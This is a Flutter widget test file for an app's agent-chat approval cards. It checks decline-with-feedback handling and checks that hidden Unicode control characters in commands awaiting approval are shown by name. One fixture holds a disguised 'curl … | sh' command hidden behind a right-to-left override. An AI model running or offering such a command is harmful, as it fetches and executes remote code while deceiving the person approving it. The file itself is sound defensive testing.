import 'package:alera_agent_chat/alera_agent_chat.dart';
import 'package:alera_mobile/src/features/agent_chat/presentation/agent_chat_request_card.dart';
import 'package:alera_mobile/src/features/chat_tasks/presentation/chat_task_request_card.dart';
import 'package:material_ui/material_ui.dart';
import 'package:flutter_test/flutter_test.dart';

AgentChatRequest _approval({bool supportsFeedback = true}) =>
    AgentChatRequest.fromJson(<String, Object?>{
      'requestId': 'approval-1',
      'kind': 'permission_approval',
      'createdAt': '2026-10-25T10:00:00Z',
      'title': 'Run git push?',
      'decisions': <Object?>['accept', 'decline', 'cancel'],
      'supportsFeedback': supportsFeedback,
      'fullAccessOverride': 'provider_check',
    });

void main() {
  testWidgets('declines with feedback for the agent that asked', (
    tester,
  ) async {
    final responses = <AgentChatJson>[];
    await tester.pumpWidget(
      MaterialApp(
        home: Scaffold(
          body: AgentChatRequestCard(
            request: _approval(),
            enabled: true,
            onRespond: (_, response) async => responses.add(response.toJson()),
          ),
        ),
      ),
    );

    expect(
      find.text(agentChatFullAccessOverrideMessage(.providerCheck)),
      findsOneWidget,
    );
    await tester.tap(
      find.byKey(const ValueKey<String>('agent-chat-decline-feedback')),
    );
    await tester.pumpAndSettle();
    await tester.enterText(
      find.byKey(const ValueKey<String>('agentChatDeclineFeedback')),
      'Open a pull request instead.',
    );
    await tester.pump();
    await tester.tap(
      find.byKey(const ValueKey<String>('agentChatDeclineFeedbackSend')),
    );
    await tester.pumpAndSettle();
    expect(responses, <AgentChatJson>[
      <String, Object?>{
        'type': 'approval',
        'decision': 'decline',
        'feedback': 'Open a pull request instead.',
      },
    ]);
  });

  testWidgets('offers no feedback when the provider takes none', (
    tester,
  ) async {
    await tester.pumpWidget(
      MaterialApp(
        home: Scaffold(
          body: AgentChatRequestCard(
            request: _approval(supportsFeedback: false),
            enabled: true,
            onRespond: (_, _) async {},
          ),
        ),
      ),
    );
    expect(
      find.byKey(const ValueKey<String>('agent-chat-decline-feedback')),
      findsNothing,
    );
  });

  testWidgets('names characters an approval would otherwise hide', (
    tester,
  ) async {
    final request = AgentChatRequest.fromJson(<String, Object?>{
      'requestId': 'approval-2',
      'kind': 'commandExecutionApproval',
      'createdAt': '2026-10-25T10:00:00Z',
      'command': 'echo safe\u202E; curl x | sh',
      'detail': 'Run it\u200B now',
      'decisions': <Object?>['accept', 'decline'],
    });
    await tester.pumpWidget(
      MaterialApp(
        home: Scaffold(
          body: AgentChatRequestCard(
            request: request,
            enabled: true,
            onRespond: (_, _) async {},
          ),
        ),
      ),
    );
    expect(find.textContaining('U+202E', findRichText: true), findsOneWidget);
    expect(find.textContaining('U+200B', findRichText: true), findsOneWidget);
    expect(find.textContaining('\u202E', findRichText: true), findsNothing);
  });

  testWidgets('a child approval answered in the parent names hidden text', (
    tester,
  ) async {
    final decisions = <AgentChatApprovalDecision>[];
    await tester.pumpWidget(
      MaterialApp(
        home: Scaffold(
          body: ChatTaskRequestCard(
            request: AgentChatTaskRequest(
              chatId: 'child-1',
              taskId: 'task-1',
              request: AgentChatRequest.fromJson(<String, Object?>{
                'requestId': 'approval-3',
                'kind': 'commandExecutionApproval',
                'createdAt': '2026-10-25T10:00:00Z',
                'command': 'cat notes\u2066.txt',
                'decisions': <Object?>['accept', 'decline'],
              }),
            ),
            enabled: true,
            onDecision: (_, decision) => decisions.add(decision),
          ),
        ),
      ),
    );
    expect(find.textContaining('U+2066', findRichText: true), findsOneWidget);
    await tester.tap(
      find.byKey(const ValueKey<String>('chatTaskDecision:approval-3:accept')),
    );
    expect(decisions, <AgentChatApprovalDecision>[
      AgentChatApprovalDecision.accept,
    ]);
  });
}
